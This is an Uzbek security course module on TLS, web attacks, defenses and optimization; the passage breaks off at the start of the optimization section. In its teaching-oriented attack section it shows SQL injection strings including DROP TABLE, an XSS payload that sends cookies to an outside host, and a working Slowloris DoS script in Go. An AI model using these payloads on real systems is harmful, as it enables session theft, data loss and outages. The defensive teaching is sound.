# Modul 3 — Security & Optimization: himoya va tezlik

TezYetkaz'ning eng qora kuni — 2023-yilning kuzida bo'ldi. Kimdir jamoaga xat yozdi: "Sizning mijozlaringizning telefon raqamlari va manzillari internetda sotilyapti". Tekshirishdi — rost edi. Muammoning ildizi qo'rqinchli darajada oddiy edi: TezYetkaz API'si `http://` orqali ishlardi — ya'ni **shifrlanmagan**. Mijoz buyurtma berganda, uning ismi, telefon raqami, uy manzili — hammasi ochiq matn ko'rinishida simdan oqib o'tar edi. Ochiq Wi-Fi'dagi (kafe, aeroport) har qanday odam oddiy asbob bilan bu ma'lumotni "eshitib" olishi mumkin edi. Hech qanday murakkab hujum kerak emas — shunchaki quloq solib turish yetardi.

Bu falokat butun modulning mavzusi. Birinchi bo'lim — **encryption**: nega `http://` o'lim, `https://` esa hayot, va o'sha kichik qulf belgisi ortida qanday matematik mo''jiza yashiringan. Keyin biz **hujumchi tomonga o'tamiz** — o'z serverimizga o'zimiz hujum qilamiz (SQL injection, XSS, DoS), chunki himoyani faqat hujumni tushungan odam qura oladi. Uchinchi bo'limda **himoyachi** bo'lamiz. Va oxirida — tezlik: **optimizatsiya texnikalari**, chunki xavfsiz, lekin sekin server ham mijozni yo'qotadi.

Ogohlantirish: bu moduldagi hujum texnikalari **faqat o'z serveringizda, o'rganish maqsadida** ishlatiladi. Birovning ruxsatisiz tizimiga hujum qilish — jinoyat. Biz hujumni himoyani qurish uchun o'rganamiz, buzish uchun emas.

---

## 3.1 Encryption: bu yerda nimalar yozilgan?

Xatni ochiq otkritkada jo'natsangiz, uni yetkazguncha o'ndan ortiq qo'ldan o'tadi — har biri o'qiy oladi. Muhrlangan konvertda jo'natsangiz — faqat oluvchi ochadi. Internetda `http://` — bu otkritka, `https://` — bu muhrlangan konvert. TezYetkaz falokatining sababi — ular otkritka ishlatgan edi.

**Encryption** (shifrlash) — ma'lumotni faqat kalitga ega bo'lgan odam o'qiy oladigan shaklga aylantirish. HTTPS'dagi "S" — bu **TLS** (Transport Layer Security), ya'ni HTTP'ni shifrlangan tunnel ichidan o'tkazadigan qatlam.

TLS uchta narsani kafolatlaydi — uchalasini ham tushunish shart:

1. **Maxfiylik** (confidentiality) — ma'lumot shifrlangan, oradagi hech kim o'qiy olmaydi.
2. **Yaxlitlik** (integrity) — ma'lumot yo'lda o'zgartirilmaganini tekshirib bo'ladi. Kimdir bitta bayt o'zgartirsa — sezib qolinadi.
3. **Autentifikatsiya** (authentication) — siz gaplashayotgan server haqiqatan `tezyetkaz.uz` ekaniga ishonch. Kimdir o'zini TezYetkaz deb ko'rsatolmaydi.

Uchinchisi juda muhim: shifrlashning o'zi yetarli emas — agar siz **soxta** server bilan shifrlangan aloqa qursangiz, foydasi yo'q. Shuning uchun TLS'da **sertifikatlar** bor.

### Ikki xil qulf: simmetrik va asimmetrik

Shifrlashning ikki turi bor, va TLS ikkalasini ham aqlli tarzda birlashtiradi.

**Simmetrik shifrlash** — bitta kalit ham qulflaydi, ham ochadi. Uy kaliti kabi: bir xil kalit eshikni yopadi va ochadi. Tez va samarali. Muammo: kalitni qanday qilib ikki tomon ham xavfsiz olishadi? Simdan yuborsangiz, o'sha "quloq solib turgan" odam kalitni ham eshitib oladi. Boshi berk ko'cha.

**Asimmetrik shifrlash** — ikkita kalit: **public** (ochiq) va **private** (maxfiy). Public kalit bilan shifrlangan narsani faqat private kalit ochadi, va aksincha. Sehri shu: public kalitni butun dunyoga bemalol tarqatasiz — u bilan faqat **shifrlash** mumkin, ochish mumkin emas. Pochta qutisi kabi: hamma unga xat tashlay oladi (public), lekin faqat egasida qutini ochadigan kalit bor (private). Muammo: asimmetrik shifrlash **sekin** — katta ma'lumotni shu bilan shifrlash qimmat.

> Simmetrik shifrlash — bitta umumiy kalit, tez, lekin kalitni almashish muammosi. Asimmetrik shifrlash — public/private kalit jufti, sekin, lekin kalitni xavfsiz almashish imkonini beradi.

### TLS handshake: ikkalasini birlashtirish

TLS geniallik shundaki, u ikki turni birlashtiradi: **asimmetrik shifrlash bilan xavfsiz tarzda umumiy simmetrik kalitni kelishib oladi**, keyin butun suhbatni tez simmetrik shifrlash bilan olib boradi. Oddiylashtirilgan handshake:

```
1. Client ──► Server:  "Salom, gaplashaylik. Men shu shifrlarni bilaman."
2. Server ──► Client:  "Salom. Mana mening SERTIFIKATIM (ichida public kalit)."
3. Client:             Sertifikatni tekshiradi (haqiqiy tezyetkaz.uz'mi?).
                       Umumiy simmetrik kalitni yasaydi, uni serverning
                       PUBLIC kaliti bilan shifrlab yuboradi.
4. Server:             O'z PRIVATE kaliti bilan ochadi — endi ikkovida
                       ham bir xil simmetrik kalit bor.
5. Ikkalasi:           Bundan keyin hamma narsa tez simmetrik shifr bilan.
```

Nozik nuqta: simmetrik kalit **hech qachon ochiq holda simdan o'tmaydi** — u serverning public kaliti bilan shifrlab yuboriladi, uni faqat private kalitga ega bo'lgan haqiqiy server ocha oladi. "Quloq solib turgan" odam shifrlangan kalitni ko'radi, lekin ocholmaydi. Boshi berk ko'cha ochildi.

### Sertifikat va ishonch zanjiri

2-qadamdagi "sertifikat" nima? Bu — serverning public kaliti + uning domen nomi, va eng muhimi — bularni **CA** (Certificate Authority, sertifikat markazi) tomonidan imzolangani. CA — bu hamma ishonadigan "notarius". Brauzeringizga o'nlab CA'ning ishonch belgisi oldindan o'rnatilgan. Server sertifikatni ko'rsatganda, brauzer "bu sertifikatni men ishonadigan CA imzolaganmi?" deb tekshiradi. Ha bo'lsa — ishonadi. Yo'q bo'lsa — o'sha qo'rqinchli "bu sayt xavfli" ogohlantirishini chiqaradi.

O'z serveringiz uchun TLS'ni sinab ko'ramiz. Avval **o'z-o'zini imzolagan** (self-signed) sertifikat yasaymiz (o'rganish uchun; real saytda CA'dan olinadi, masalan bepul Let's Encrypt):

```bash
# self-signed sertifikat va private kalit yasaymiz
openssl req -x509 -newkey rsa:2048 -keyout kalit.pem -out sert.pem \
  -days 365 -nodes -subj "/CN=localhost"
```

Bu ikki fayl yaratadi: `sert.pem` (sertifikat, ichida public kalit) va `kalit.pem` (private kalit — buni HECH KIMGA bermang). Endi HTTPS server:

```go
// https_server.go — TLS bilan shifrlangan server
package main

import (
	"fmt"
	"net/http"
)

func main() {
	http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		// TLS orqali kelgan so'rovni tekshiramiz
		if r.TLS != nil {
			fmt.Fprintf(w, "Salom! Ulanish SHIFRLANGAN.\nShifr: %x\n", r.TLS.CipherSuite)
		} else {
			fmt.Fprintln(w, "Ulanish shifrlanmagan!")
		}
	})

	fmt.Println("HTTPS server https://localhost:8443 da...")
	// ListenAndServeTLS — sertifikat va kalitni beramiz
	err := http.ListenAndServeTLS(":8443", "sert.pem", "kalit.pem", nil)
	if err != nil {
		fmt.Println("Xato:", err)
	}
}
```

```bash
go run https_server.go
```

Sinash (self-signed bo'lgani uchun `-k` bilan tekshiruvni o'chiramiz):

```bash
curl -k -v https://localhost:8443/
```

`-v` chiqishida TLS handshake'ni ko'rasiz:

```
* TLSv1.3 (OUT), TLS handshake, Client hello
* TLSv1.3 (IN), TLS handshake, Server hello
* TLSv1.3 (IN), TLS handshake, Certificate
* SSL connection using TLSv1.3 / TLS_AES_128_GCM_SHA256
...
< HTTP/1.1 200 OK
Salom! Ulanish SHIFRLANGAN.
Shifr: 1301
```

Mana — yuqoridagi handshake diagrammasi jonlandi: Client hello, Server hello, Certificate, keyin shifrlangan aloqa. `TLSv1.3` — eng zamonaviy versiya. Endi TezYetkaz mijozlarining ma'lumoti simda shifrlangan holda oqadi — "quloq solgan" odam faqat tushunarsiz baytlarni ko'radi.

> **🔧 Kapot ostida**
>
> "Simda nima ko'rinadi?" savolining javobini o'z ko'zingiz bilan ko'ring. `http://` serverga `tcpdump -A` (matn ko'rinishida) bilan quloq solsangiz, yuborilgan parol, ism, manzil — hammasi **ochiq o'qiladi**. Endi `https://` serverga xuddi shunday quloq solsangiz — faqat tasodifiy baytlar, hech narsa tushunib bo'lmaydi. Faqat handshake boshidagi bir necha maydon (masalan, SNI — qaysi domenga ulanayotganingiz) ochiq qoladi (TLS 1.3 buni ham yashirishga urinadi — ECH). Yana bir muhim tafsilot: TLS 1.3'da handshake **atigi 1 round-trip** (avval TLS 1.2'da 2 edi), va avval ulangan serverga 0-RTT ham mumkin. Bu 2-modulda QUIC haqida gaplashganimiz bilan bog'liq — QUIC TLS 1.3'ni o'z ichiga singdirgan. Tezlik va xavfsizlik shu yerda uchrashadi.

> **⚠️ Amaliyotda**
>
> Eng ko'p uchraydigan halokatli xato — **private kalitni (`kalit.pem`) git'ga qo'shib yuborish** yoki serverdan sizib chiqishiga yo'l qo'yish. Private kalit qo'lga tushsa, hujumchi o'zini sizning serveringiz deb ko'rsata oladi (autentifikatsiya buziladi) va eski trafikni ochib olishi mumkin. Private kalit hech qachon repozitoriyga, logga, yoki xabarga tushmasin — u faqat serverda, cheklangan ruxsat bilan (`chmod 600`) yashasin. Ikkinchi keng tarqalgan xato — **sertifikat muddati tugaganini sezmay qolish**. Sertifikatning amal qilish muddati bor (Let's Encrypt — 90 kun), tugasa butun sayt "xavfli" bo'lib qoladi. Uni **avtomatik yangilash** (`certbot` cron) — majburiy. Ko'p yirik saytlar aynan "sertifikat tugab qoldi" tufayli soatlab ishlamay qolgan.

### 📝 O'zingizni sinang

**Test**

1. TLS uchta narsani kafolatlaydi. Qaysi biri "ma'lumot yo'lda o'zgartirilmaganini tekshirish"?
   A) Maxfiylik (confidentiality)
   B) Yaxlitlik (integrity)
   C) Autentifikatsiya
   D) Tezlik

2. Simmetrik va asimmetrik shifrlashning asosiy farqi nima?
   A) Simmetrik sekinroq
   B) Simmetrik — bitta kalit; asimmetrik — public/private kalit jufti
   C) Asimmetrik shifrlanmaydi
   D) Farqi yo'q

3. TLS handshake'da simmetrik kalit qanday xavfsiz almashiladi?
   A) Ochiq matn ko'rinishida yuboriladi
   B) Serverning public kaliti bilan shifrlab yuboriladi, faqat private kalit ochadi
   C) DNS orqali
   D) Kalit umuman almashilmaydi

4. Sertifikatni kim imzolaydi va nega bu muhim?
   A) Server o'zi; muhim emas
   B) CA (sertifikat markazi); brauzer u ishonadigan CA imzolaganini tekshiradi
   C) Client; xavfsizlik uchun
   D) DNS server; tezlik uchun

5. Nega TLS ikkala shifrlash turini birlashtiradi?
   A) Chiroyli bo'lgani uchun
   B) Asimmetrik bilan xavfsiz kalit almashib, keyin tez simmetrik bilan suhbat olib boradi
   C) Ikkalasi ham bir xil tezlikda
   D) Standart shunday talab qiladi

**Amaliy topshiriq**

1. `tcpdump -i lo -A 'port 8443'` (HTTPS) va `tcpdump -i lo -A 'port 8080'` (oddiy HTTP, 1-modul serveri) bilan bir xil ma'lumot yuboring. Ikkalasida simda nima ko'rinishini solishtiring. HTTP'da matnni o'qiy oldingizmi? HTTPS'da-chi?
2. Self-signed sertifikat yasab, `https_server.go`'ni ishga tushiring. Endi `curl` bilan **`-k`siz** so'rov yuboring: `curl -v https://localhost:8443/`. Qanday xato chiqdi? Nega? (Bu — CA imzolamaganining oqibati.)
3. Biror real saytning sertifikatini ko'ring: `openssl s_client -connect google.com:443 </dev/null | openssl x509 -noout -text`. Uni qaysi CA imzolagan? Muddati qachon tugaydi?

**Mulohaza savollari**

1. TezYetkaz falokatida shifrlashning uchta kafolatidan qaysi biri buzilgan edi? Agar ular faqat shifrlab, lekin sertifikat tekshirmasa, muammo hal bo'larmidi?
2. Nega asimmetrik shifrlash bilan **butun** suhbatni olib bormaydilar (nega simmetrikka o'tishadi)? Tezlik nima uchun bu qadar muhim?
3. Private kalit sizib chiqsa, aynan qaysi kafolatlar buziladi? Nega eski, saqlab qo'yilgan trafik ham xavf ostida qoladi?

---

## 3.2 Serverga hujum qilamiz

Himoyani qurish uchun avval hujumni tushunish kerak. Qulf ustasi o'g'rilar qanday buzishini bilishi shart. Bu bo'limda o'z serverimizga o'zimiz hujum qilamiz — uch eng keng tarqalgan hujum turini o'z qo'limiz bilan bajarib, keyingi bo'limda ularni yopamiz.

> **Ogohlantirish:** bularning barchasi faqat **o'z, lokal serveringizda** bajariladi. Birovning tizimiga ruxsatsiz hujum — O'zbekiston Jinoyat kodeksi bo'yicha ham jinoiy javobgarlik. Biz o'g'irni tushunamiz, o'g'ri bo'lmaymiz.

### Hujum 1: SQL Injection

Eng mashhur va eng halokatli veb-hujum. Ildizi — **foydalanuvchi kiritgan ma'lumotni ishonchli deb qabul qilish**. Tasavvur qiling, TezYetkaz'da restoran qidiruvi shunday yozilgan:

```go
// XATO KOD — hech qachon shunday yozmang!
func qidir(db *sql.DB, nom string) {
	// Foydalanuvchi kiritgan `nom`ni to'g'ridan-to'g'ri so'rovga yopishtiryapmiz
	sorov := "SELECT * FROM restoranlar WHERE nomi = '" + nom + "'"
	db.Query(sorov)
}
```

Oddiy foydalanuvchi `Osh` deb yozsa, so'rov: `SELECT * FROM restoranlar WHERE nomi = 'Osh'`. Hammasi joyida. Lekin hujumchi `nom` maydoniga shuni yozadi:

```
' OR '1'='1
```

Endi so'rov shunga aylanadi:

```sql
SELECT * FROM restoranlar WHERE nomi = '' OR '1'='1'
```

`'1'='1'` — har doim rost. Demak, so'rov **butun jadvalni** qaytaradi. Bu hali boshi. Hujumchi bundan battarini yozishi mumkin:

```
'; DROP TABLE restoranlar; --
```

So'rov ikkiga bo'linadi: birinchisi qidiruv, ikkinchisi — **butun jadvalni o'chirish**. `--` qolgan qismini izohga aylantiradi. Bir qatorlik kiritish bilan butun ma'lumotlar bazasi yo'q bo'ladi. Yoki bundan yomonrog'i — hujumchi barcha foydalanuvchilarning parollari, telefon raqamlarini `UNION SELECT` bilan so'rib oladi. TezYetkaz'ning "ma'lumotlar sotilyapti" falokati aynan shunday boshlanishi mumkin edi.

### Hujum 2: XSS (Cross-Site Scripting)

SQL injection ma'lumotlar bazasiga hujum bo'lsa, XSS — **boshqa foydalanuvchilarga** hujum. Ildizi bir xil: ishonchsiz kiritishni tekshirmasdan ishlatish, lekin bu safar HTML sahifada.

TezYetkaz'da restoran sharhlari (review) bor deylik. Server sharhni shunchaki sahifaga qo'yadi:

```go
// XATO — foydalanuvchi sharhini tekshirmasdan HTMLga qo'yish
fmt.Fprintf(w, "<div>Sharh: %s</div>", sharh)
```

Oddiy sharh: `Juda mazali!` — muammosiz. Lekin hujumchi sharh sifatida shuni yozadi:

```html
<script>fetch('https://ogri.uz/ogrla?cookie='+document.cookie)</script>
```

Endi bu sharhni **ko'rgan har bir foydalanuvchining** brauzerida o'sha skript ishlaydi — va ularning cookie'sini (ya'ni login sessiyasini) hujumchining serveriga yuboradi. Hujumchi endi o'sha foydalanuvchilar nomidan tizimga kira oladi. Bir kishi yozgan sharh — mingta qurbon.

### Hujum 3: DoS (Denial of Service)

Ba'zan hujumchi ma'lumot o'g'irlamaydi — shunchaki serverni **ishdan chiqaradi**. 2-modulda tanishgan **Slowloris** hujumini eslang. Serverga ulanadi, HTTP so'rovni **juda sekin** — bir baytdan, uzoq pauzalar bilan — yuboradi, lekin tugatmaydi. Server "so'rov hali kelib bo'lmadi" deb ulanishni ochiq ushlab, kutib turadi. Hujumchi mingta shunday "sekin" ulanish ochsa, server barcha ulanish slotlarini shu kutishga sarflab, haqiqiy mijozlarga joy qolmaydi.

O'z serveringizga sinab ko'rish uchun oddiy skript (2-moduldagi `mini_http.go`ga qarshi):

```go
// slowloris_demo.go — DoS demonstratsiyasi (FAQAT O'Z SERVERINGIZGA)
package main

import (
	"fmt"
	"net"
	"time"
)

func main() {
	const ulanishlar = 200
	for i := 0; i < ulanishlar; i++ {
		conn, err := net.Dial("tcp", "localhost:8080")
		if err != nil {
			fmt.Println("Ulanish", i, "muvaffaqiyatsiz:", err)
			continue
		}
		// So'rovni BOSHLAYMIZ, lekin TUGATMAYMIZ
		fmt.Fprintf(conn, "GET / HTTP/1.1\r\nHost: localhost\r\n")
		// \r\n bo'sh qatorni ATAYLAB yubormaymiz — server kutadi
		go func(c net.Conn) {
			for {
				// har 10 sekundda bitta keraksiz header — ulanishni "tirik" tutamiz
				time.Sleep(10 * time.Second)
				fmt.Fprintf(c, "X-Kutish: %d\r\n", time.Now().Unix())
			}
		}(conn)
	}
	fmt.Printf("%d ta sekin ulanish ochildi. Server bo'g'ilyapti...\n", ulanishlar)
	time.Sleep(5 * time.Minute) // ulanishlarni ushlab turamiz
}
```

Agar serveringizda timeout bo'lmasa (2.6'dagi ogohlantirishni eslang), bu 200 ta ulanish uni bo'g'a boshlaydi.

> **🔧 Kapot ostida**
>
> SQL injection nega ishlaydi? Chunki ma'lumotlar bazasi so'rov **matnini** oladi va uni parse qiladi — u qayerda "sizning kodingiz", qayerda "foydalanuvchi ma'lumoti" ekanini ajratmaydi. Siz string birlashtirib (`"..." + nom`) yasagan so'rovda ma'lumot va buyruq **aralashib** ketadi. Hujumchi aynan shu aralashuvdan foydalanib, o'z "ma'lumot"ini "buyruq"qa aylantiradi. Bu — kompyuter xavfsizligining eng fundamental muammosi: **ma'lumot (data) va kod (code) chegarasining buzilishi**. XSS ham xuddi shu — brauzer HTML matnida qayer "kontent", qayer "skript" ekanini teg (`<script>`) bo'yicha ajratadi, va sizning tekshirilmagan kiritishingiz o'sha tegni kiritib, "kontent"ni "kod"qa aylantiradi. Yechim ham shundan kelib chiqadi (keyingi bo'lim): ma'lumot va kodni **hech qachon aralashtirmaslik**.

> **⚠️ Amaliyotda**
>
> Ko'p dasturchi "mening saytim kichkina, kimga kerak menga hujum qilish" deb o'ylaydi — bu eng xavfli fikr. Hujumlarning aksariyati **avtomatik botlar** tomonidan qilinadi: ular internetni tinimsiz skanerlab, `' OR '1'='1` kabi standart hujumlarni **hamma** saytga sinab ko'radi. Sizni kimdir tanlab hujum qilmaydi — bot shunchaki hamma joyga uradi va himoyasiz topganini yeydi. TezYetkaz kichkina ekanida ham botlar uni skanerlagan. Xavfsizlik "keyinroq qo'shamiz" degan narsa emas — u birinchi qatordan bo'lishi kerak.

### 📝 O'zingizni sinang

**Test**

1. SQL injection'ning asosiy sababi nima?
   A) Sekin ma'lumotlar bazasi
   B) Foydalanuvchi kiritgan ma'lumotni to'g'ridan-to'g'ri so'rov matniga yopishtirish
   C) Shifrlash yo'qligi
   D) Noto'g'ri port

2. `' OR '1'='1` kiritilsa nima bo'ladi?
   A) Xato beradi
   B) `WHERE` sharti har doim rost bo'lib, butun jadval qaytadi
   C) Server o'chadi
   D) Hech narsa

3. XSS hujumi kimga zarar yetkazadi?
   A) Ma'lumotlar bazasiga
   B) Zararli kontentni ko'rgan boshqa foydalanuvchilarga
   C) Faqat hujumchining o'ziga
   D) DNS serverga

4. Slowloris DoS hujumi qanday ishlaydi?
   A) Ko'p ma'lumot yuborib
   B) So'rovni juda sekin, tugatmasdan yuborib, ulanish slotlarini band qilib
   C) Parolni topib
   D) Sertifikatni buzib

5. SQL injection va XSS'ning umumiy ildizi nima?
   A) Sekin tarmoq
   B) Ma'lumot (data) va kod (code) chegarasining buzilishi
   C) Shifrlash yo'qligi
   D) Noto'g'ri DNS

**Amaliy topshiriq**

1. Kichik, **maxsus zaif** server yozing (o'rganish uchun): u SQLite bilan ishlab, `?nom=` parametrini string birlashtirish orqali so'rovga qo'ysin. `curl "http://localhost:8080/qidir?nom=Osh"` bilan normal, keyin `curl "http://localhost:8080/qidir?nom=' OR '1'='1"` bilan injection sinab ko'ring. Farqni ko'ring. (Keyingi bo'limda buni tuzatasiz.)
2. XSS'ni sinang: sharh qabul qiladigan va uni tekshirmasdan sahifaga chiqaradigan mini-server yozing. Sharh sifatida `<script>alert('XSS')</script>` yuboring va brauzerda ochib ko'ring. Skript ishladimi? (Alert dialog chiqadi — bu XSS ishlaganining belgisi.)
3. `slowloris_demo.go`'ni 2.6'dagi **timeout'siz** `mini_http.go`ga qarshi ishlating. Server bo'g'ildimi? Endi timeout'li versiyaga qarshi ishlating — farq bormi?

**Mulohaza savollari**

1. "Mening saytim kichkina, kimga kerak" fikri nega xavfli? Avtomatik botlar bu hisobni qanday buzadi?
2. SQL injection va XSS bir xil ildizga (data/code aralashuvi) ega. Bu sizga himoya strategiyasi haqida qanday umumiy tamoyil beradi?
3. DoS hujumida hujumchi hech narsa o'g'irlamaydi. Nega u baribir katta zarar (TezYetkaz'ning gavjum vaqtdagi ishdan chiqishi kabi) yetkazishi mumkin?

---

## 3.3 Serverni himoya qilamiz

Endi qulf ustasi bo'lamiz. O'tgan bo'limdagi har bir hujumni yopamiz. Yaxshi xabar: aksariyat himoya oddiy va tizimli — chunki hujumlar umumiy ildizga ega, himoya ham umumiy tamoyilga tayanadi.

### Himoya 1: SQL injection'ga qarshi — Prepared Statements

Yagona to'g'ri yechim — **ma'lumot va so'rov matnini hech qachon aralashtirmaslik**. Buni **parametrlangan so'rov** (prepared statement) qiladi: so'rov "shabloni"ni alohida, ma'lumotni alohida yuborasiz. Ma'lumotlar bazasi ularni **hech qachon** aralashtirmaydi — foydalanuvchi kiritgan narsa doim "ma'lumot" bo'lib qoladi, hech qachon "buyruq" bo'lmaydi.

```go
// TO'G'RI KOD — parametrlangan so'rov
func qidir(db *sql.DB, nom string) (*sql.Rows, error) {
	// `?` — bu joyga ma'lumot keladi, lekin AJRATILGAN holda
	sorov := "SELECT * FROM restoranlar WHERE nomi = ?"
	// `nom` alohida argument sifatida uzatiladi — matnga yopishtirilmaydi
	return db.Query(sorov, nom)
}
```

Endi hujumchi `' OR '1'='1` yozsa ham, u shunchaki "nomi `' OR '1'='1` bo'lgan restoran"ni qidiradi (bunday restoran yo'q) — so'rovga **buyruq sifatida** ta'sir qila olmaydi. `?` (yoki PostgreSQL'da `$1`) — bu chegarani buzilmas qiladi. Bu qoida oddiy: **hech qachon** string birlashtirish bilan so'rov yasamang. Hech qachon. Istisnosiz.

### Himoya 2: XSS'ga qarshi — Output Escaping

Ildiz bir xil: ma'lumotni koddan ajratish. Yechim — foydalanuvchi kiritgan matnni HTMLga qo'yishdan oldin **zararsizlantirish** (escape): `<` belgisini `&lt;` ga, `>` ni `&gt;` ga aylantirish. Shunda brauzer uni **matn** deb ko'radi, teg deb emas. Go'da `html/template` buni **avtomatik** qiladi:

```go
// TO'G'RI — html/template avtomatik escape qiladi
package main

import (
	"html/template"
	"net/http"
)

func main() {
	tmpl := template.Must(template.New("sharh").Parse(`<div>Sharh: {{.}}</div>`))
	http.HandleFunc("/sharh", func(w http.ResponseWriter, r *http.Request) {
		sharh := r.URL.Query().Get("matn")
		tmpl.Execute(w, sharh) // {{.}} avtomatik escape qilinadi
	})
	http.ListenAndServe(":8080", nil)
}
```

Endi hujumchi `<script>alert('XSS')</script>` yuborsa, sahifada `&lt;script&gt;...` bo'lib chiqadi — brauzer buni matn sifatida ko'rsatadi, skript ishlamaydi. Diqqat: Go'da `text/template` emas, **`html/template`** ishlating — ikkinchisi kontekstga qarab avtomatik escape qiladi. Bu farqni bilmaslik — keng tarqalgan xato.

### Himoya 3: DoS'ga qarshi — Timeout va limitlar

2.6'da aytganimizdek, har bir server timeout va limitga ega bo'lishi shart. Go'da bu oson:

```go
// TO'G'RI — timeout va limitli server
package main

import (
	"net/http"
	"time"
)

func main() {
	srv := &http.Server{
		Addr:              ":8080",
		ReadHeaderTimeout: 5 * time.Second,  // Slowloris'ga qarshi!
		ReadTimeout:       10 * time.Second, // butun so'rovni o'qish chegarasi
		WriteTimeout:      10 * time.Second, // javob yozish chegarasi
		IdleTimeout:       60 * time.Second, // keep-alive bo'sh ulanish chegarasi
		MaxHeaderBytes:    1 << 20,          // header maks 1MB
	}
	http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte("Himoyalangan server"))
	})
	srv.ListenAndServe()
}
```

`ReadHeaderTimeout` — Slowloris'ning to'g'ridan-to'g'ri javobi: agar client header'larni 5 sekundda yuborib bo'lmasa, ulanish uziladi. Sekin hujumchi endi slotni abadiy ushlay olmaydi. Bularga qo'shimcha, **rate limiting** (bir IP'dan kelayotgan so'rovlar sonini cheklash) kerak — buni 4-modulda proxy darajasida chuqur ko'ramiz.

### Himoyaning umumiy qatlamlari

Alohida hujumlardan tashqari, har bir jiddiy server quyidagi "qatlamli himoya"ga ega bo'ladi:

- **HTTPS majburiy** (3.1) — `http://` so'rovlarni `https://`ga yo'naltirish, `HSTS` header bilan brauzerga "doim HTTPS ishlat" deyish.
- **Xavfsizlik header'lari** — `Content-Security-Policy` (XSS'ni yanada kamaytiradi), `X-Content-Type-Options: nosniff`, `X-Frame-Options` (clickjacking'ga qarshi).
- **Autentifikatsiya va avtorizatsiya** — kim ekaningizni tekshirish (auth) va nima qilishga haqli ekaningizni tekshirish (authz). Buyurtmani faqat egasi ko'ra olsin — birovning `?buyurtma_id=5`ini o'zgartirib boshqa birovnikini ko'rib bo'lmasin (bu — IDOR hujumi).
- **Sezgir ma'lumotni log qilmaslik** — parol, token, karta raqamini logga yozmang. Loglar ko'pincha kamroq himoyalangan.
- **Eng kam imtiyoz** (least privilege) — ma'lumotlar bazasi foydalanuvchisiga faqat kerakli huquq bering; veb-server `DROP TABLE` qila olmasin.

> **🔧 Kapot ostida**
>
> Prepared statement nega SQL injection'ni **butunlay** yopadi? Chunki ma'lumotlar bazasi so'rov shablonini (`SELECT ... WHERE nomi = ?`) **oldindan**, ma'lumotsiz parse qiladi va uning ijro rejasini tuzadi. So'rovning **tuzilishi** shu payt qat'iy belgilanadi. Keyin ma'lumot (`nom`) alohida kanal orqali keladi va faqat `?` o'rniga **qiymat** sifatida qo'yiladi — u endi so'rovning tuzilishini o'zgartira olmaydi, chunki tuzilma allaqachon "muzlab qolgan". Data va code jismonan boshqa kanaldan yuriladi. Bonus: bu tezroq ham — bir xil shablonli ko'p so'rov uchun parse va reja bir marta qilinadi, keyin qayta ishlatiladi. Xavfsizlik va tezlik yana bir joyda uchrashdi.

> **⚠️ Amaliyotda**
>
> Eng ayanchli xato — himoyani "qo'lda" qilishga urinish: "men foydalanuvchi kiritgan matndan `'` va `<script>` so'zlarini olib tashlayman, tamom". Bu **hech qachon** ishlamaydi. Hujumchilar minglab chetlab o'tish yo'lini biladi: `<ScRiPt>`, `<img onerror=...>`, kodlangan belgilar, va h.k. "Qora ro'yxat" (yomon narsalarni to'sish) doim yutqazadi, chunki barcha yomon variantni sanab bo'lmaydi. To'g'ri yondashuv — **kutubxonaga ishonish**: prepared statement, `html/template`, tekshirilgan auth kutubxonalari. Bular yillar davomida minglab mutaxassis tomonidan sinovdan o'tgan. O'zingizning "aqlli" filteringiz ularga hech qachon teng kelmaydi. Xavfsizlikda "velosipedni qayta ixtiro qilish" — falokat retsepti.

### 📝 O'zingizni sinang

**Test**

1. SQL injection'ga qarshi yagona to'g'ri yechim qaysi?
   A) `'` belgisini olib tashlash
   B) Parametrlangan so'rov (prepared statement) — data va so'rovni ajratish
   C) Shifrlash
   D) Ma'lumotlar bazasini o'chirish

2. Go'da XSS'ga qarshi qaysi paket avtomatik escape qiladi?
   A) `text/template`
   B) `html/template`
   C) `fmt`
   D) `encoding/json`

3. Slowloris'ga qarshi eng to'g'ri server sozlamasi qaysi?
   A) `WriteTimeout`
   B) `ReadHeaderTimeout`
   C) `MaxHeaderBytes`
   D) `IdleTimeout`

4. Nega "qora ro'yxat" (yomon so'zlarni to'sish) yondashuvi ishlamaydi?
   A) Sekin
   B) Barcha zararli variantni sanab bo'lmaydi; hujumchi doim chetlab o'tadi
   C) Ko'p xotira yeydi
   D) Faqat SQL uchun ishlaydi

5. IDOR hujumi nima?
   A) Sekin server
   B) `?id=5`ni o'zgartirib, boshqa birovning ma'lumotini ko'rish (avtorizatsiya buzilishi)
   C) Parolni topish
   D) DNS buzish

**Amaliy topshiriq**

1. 3.2'dagi zaif SQL serveringizni prepared statement (`?`) bilan qayta yozing. Endi `' OR '1'='1` injection'ni yana sinang — ishladimi? Hujumchi endi nima ko'radi?
2. 3.2'dagi zaif XSS serveringizni `html/template` bilan qayta yozing. `<script>alert('XSS')</script>` yuboring va brauzerda ochib ko'ring. Sahifa manbasida (`View Source`) kod qanday ko'rinyapti — `<script>` yoki `&lt;script&gt;`?
3. Timeout'li serverga (`ReadHeaderTimeout: 5s`) `slowloris_demo.go`'ni qarshi ishlating. Ulanishlar 5 sekunddan keyin uzildimi? Serverga bu safar haqiqiy `curl` so'rovi yetib bordimi?

**Mulohaza savollari**

1. SQL injection va XSS himoyasi bir xil tamoyilga (data/code ajratish) tayanadi. Bu tamoyilni o'z so'zlaringiz bilan ayting va yangi, hali ko'rmagan hujum turiga qanday qo'llash mumkinligini o'ylab ko'ring.
2. Nega xavfsizlikda "kutubxonaga ishonish" o'zing yozgandan yaxshiroq? Bu 2-moduldagi "`net/http`ni qayta ixtiro qilma" gapiga qanday o'xshaydi?
3. "Qatlamli himoya" (defense in depth) — bitta himoya yetarli emas, ko'p qatlam kerak degan g'oya. Nega? Agar sizda mukammal prepared statement bo'lsa, boshqa qatlamlar (HTTPS, header, least privilege) baribir kerakmi?

---

## 3.4 Optimizatsiya texnikalari

Xavfsiz server yasadik. Endi uni **tez** qilamiz. Sekin server ham mijozni yo'qotadi — tadqiqotlar sahifa 3 sekundda ochilmasa, foydalanuvchilarning yarmi ketishini ko'rsatadi. TezYetkaz gavjum vaqtda sekin ishlab, mijozlarni raqiblarga oy'dab yuborgan. Optimizatsiyaning oltin qoidasi bilan boshlaymiz: **avval o'lchang, keyin tuzating**. Taxminga asoslangan optimizatsiya — vaqt isrofi.

### Qoida 0: Profillash (o'lchash)

"Menimcha bu funksiya sekin" — bu ilmiy yondashuv emas. Go'da o'lchashning bir necha usuli bor. Eng oddiysi — vaqtni belgilash:

```go
boshlanish := time.Now()
// ... shubhali kod ...
